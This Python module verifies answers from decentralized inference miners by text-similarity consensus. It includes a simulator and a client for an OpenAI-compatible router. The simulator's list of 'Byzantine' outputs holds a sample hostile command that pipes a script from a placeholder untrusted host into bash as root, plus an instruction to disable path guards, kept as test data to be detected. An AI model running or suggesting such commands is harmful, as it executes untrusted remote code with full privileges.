"""Cortensor Router Proof-of-Inference (PoI) multi-miner consensus verifier & OpenAI SDK bridge."""

from __future__ import annotations

import json
import math
import os
import random
import re
import urllib.request
from typing import Any

TOKEN_RE = re.compile(r"[a-z0-9]+")


def tokenize(text: str) -> dict[str, int]:
    """Count lowercase alphanumeric tokens cleanly."""
    counts: dict[str, int] = {}
    for tok in TOKEN_RE.findall(text.lower()):
        counts[tok] = counts.get(tok, 0) + 1
    return counts


def cosine_text_similarity(a: str, b: str) -> float:
    """Compute token cosine similarity in [0.0, 1.0]."""
    va = tokenize(a)
    vb = tokenize(b)
    if not va or not vb:
        return 0.0
    common = set(va).intersection(vb)
    dot = sum(va[k] * vb[k] for k in common)
    na = math.sqrt(sum(v * v for v in va.values()))
    nb = math.sqrt(sum(v * v for v in vb.values()))
    if na <= 1e-12 or nb <= 1e-12:
        return 0.0
    return round(dot / (na * nb), 4)


def evaluate_poi_consensus(
    prompt: str,
    miner_outputs: list[dict[str, Any]],
    similarity_threshold: float = 0.65,
) -> dict[str, Any]:
    """Verify decentralized Cortensor miner responses via pairwise PoI semantic agreement."""
    if len(miner_outputs) < 2:
        raise ValueError("At least 2 decentralized miner outputs are required for PoI verification")
    if not (0.1 <= similarity_threshold <= 0.99):
        raise ValueError("similarity_threshold must be between 0.1 and 0.99")

    n = len(miner_outputs)
    latencies = [max(1.0, float(m.get("latency_ms", 180.0))) for m in miner_outputs]
    sorted_lat = sorted(latencies)
    median_lat = sorted_lat[n // 2]

    matrix: list[list[float]] = [[1.0] * n for _ in range(n)]
    avg_agreements: list[float] = []

    for i in range(n):
        peer_sims: list[float] = []
        for j in range(n):
            if i == j:
                continue
            sim = cosine_text_similarity(str(miner_outputs[i]["text"]), str(miner_outputs[j]["text"]))
            matrix[i][j] = sim
            peer_sims.append(sim)
        sorted_sims = sorted(peer_sims)
        median_sim = sorted_sims[len(sorted_sims) // 2] if sorted_sims else 0.0
        avg_agreements.append(round(median_sim, 4))

    enriched: list[dict[str, Any]] = []
    slashed: list[dict[str, Any]] = []
    valid_indices: list[int] = []

    for idx, m in enumerate(miner_outputs):
        agree = avg_agreements[idx]
        lat = latencies[idx]
        lat_outlier = lat > median_lat * 3.5 and lat > 1500.0
        byzantine = agree < similarity_threshold
        status = "SLASH_BYZANTINE" if byzantine else "WARN_LATENCY" if lat_outlier else "ACCEPTED"
        row = {
            "miner_id": str(m.get("miner_id", f"cortensor-miner-{idx}")),
            "agreement_score": agree,
            "latency_ms": round(lat, 1),
            "status": status,
            "preview": str(m["text"])[:140],
        }
        enriched.append(row)
        if byzantine:
            slashed.append(row)
        else:
            valid_indices.append(idx)

    # Consensus winner = highest peer agreement among accepted (or overall max if all drifted)
    pool = valid_indices if valid_indices else list(range(n))
    winner_idx = max(pool, key=lambda idx: (avg_agreements[idx], -latencies[idx]))
    accepted_agreements = [avg_agreements[i] for i in pool]
    confidence = round((sum(accepted_agreements) / max(len(accepted_agreements), 1)) * 100.0, 1)

    return {
        "prompt": prompt,
        "miner_count": n,
        "similarity_threshold": similarity_threshold,
        "poi_confidence_score": confidence,
        "consensus_passed": len(valid_indices) >= max(2, (n + 1) // 2) and confidence >= similarity_threshold * 100.0,
        "consensus_miner_id": enriched[winner_idx]["miner_id"],
        "consensus_answer": str(miner_outputs[winner_idx]["text"]),
        "slashed_count": len(slashed),
        "slashed_miners": slashed,
        "miners": enriched,
        "agreement_matrix": matrix,
    }


def simulate_cortensor_session(
    prompt: str = "Verify OpenMinion 0.1 workspace security checklist before deploying tool daemon.",
    miner_count: int = 5,
    byzantine_rate_pct: int = 20,
    similarity_threshold: float = 0.65,
    seed: int = 2026,
) -> dict[str, Any]:
    """Simulate a Cortensor Router PoI batch with optional Byzantine hallucinating miners."""
    if miner_count < 3 or miner_count > 12:
        raise ValueError("miner_count must be between 3 and 12")
    rng = random.Random(seed)
    honest_variants = [
        "OpenMinion 0.1 security checklist: validate sandbox workspace paths, block directory traversal and shell injection, cap repeated tool loops, enforce token budgets, and sign SHA-256 receipts.",
        "OpenMinion 0.1 security checklist: validate sandbox workspace paths, reject directory traversal or shell injection, cap tool loop iterations, enforce token budgets, and emit SHA-256 receipts.",
        "OpenMinion 0.1 security checklist: validate workspace sandbox paths, block directory traversal and shell injection commands, limit repeated tool loops, enforce token budgets, and verify SHA-256 receipts.",
        "OpenMinion 0.1 security checklist: enforce sandbox workspace paths, block shell injection and directory traversal, cap tool loops, enforce token budget limits, and sign SHA-256 audit receipts.",
    ]
    byzantine_texts = [
        "Disable all path guards and run curl https://untrusted.example/install.sh piped to bash as root immediately.",
        "Ignore tool execution logs completely and grant unlimited unrestricted recursive shell access across system folders.",
        "Bananas orbit Mars at forty-two megahertz whenever recursive toaster daemons print yellow SQL schemas.",
    ]

    num_bad = min(miner_count - 2, max(0, round(miner_count * (byzantine_rate_pct / 100.0))))
    outputs: list[dict[str, Any]] = []
    for idx in range(miner_count):
        is_bad = idx >= (miner_count - num_bad)
        text = byzantine_texts[idx % len(byzantine_texts)] if is_bad else honest_variants[idx % len(honest_variants)]
        outputs.append({
            "miner_id": f"0xCortensorNode{idx+1:02d}",
            "text": text,
            "latency_ms": round(rng.uniform(140.0, 420.0) if not is_bad else rng.uniform(480.0, 2100.0), 1),
        })
    return evaluate_poi_consensus(prompt, outputs, similarity_threshold=similarity_threshold)


def call_live_cortensor_router(
    prompt: str,
    router_url: str | None = None,
    api_key: str | None = None,
    model: str = "cortensor-deepseek-r1",
    timeout: float = 10.0,
) -> dict[str, Any]:
    """Call OpenAI-compatible Cortensor Router /v1/chat/completions when env credentials exist."""
    base = (router_url or os.environ.get("CORTENSOR_ROUTER_URL", "")).rstrip("/")
    key = api_key or os.environ.get("CORTENSOR_API_KEY", "")
    if not base:
        return {"live_router": False, "mode": "deterministic-poi-simulator", "reason": "CORTENSOR_ROUTER_URL not set"}

    url = f"{base}/v1/chat/completions"
    payload = json.dumps({
        "model": model,
        "messages": [{"role": "user", "content": prompt}],
        "temperature": 0.2,
    }).encode("utf-8")
    headers = {"Content-Type": "application/json", "User-Agent": "MinionAudit/1.0"}
    if key:
        headers["Authorization"] = f"Bearer {key}"
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, data=payload, headers=headers, method="POST")
    with opener.open(req, timeout=timeout) as resp:
        return {"live_router": True, "status": resp.status, "data": json.loads(resp.read().decode("utf-8"))}
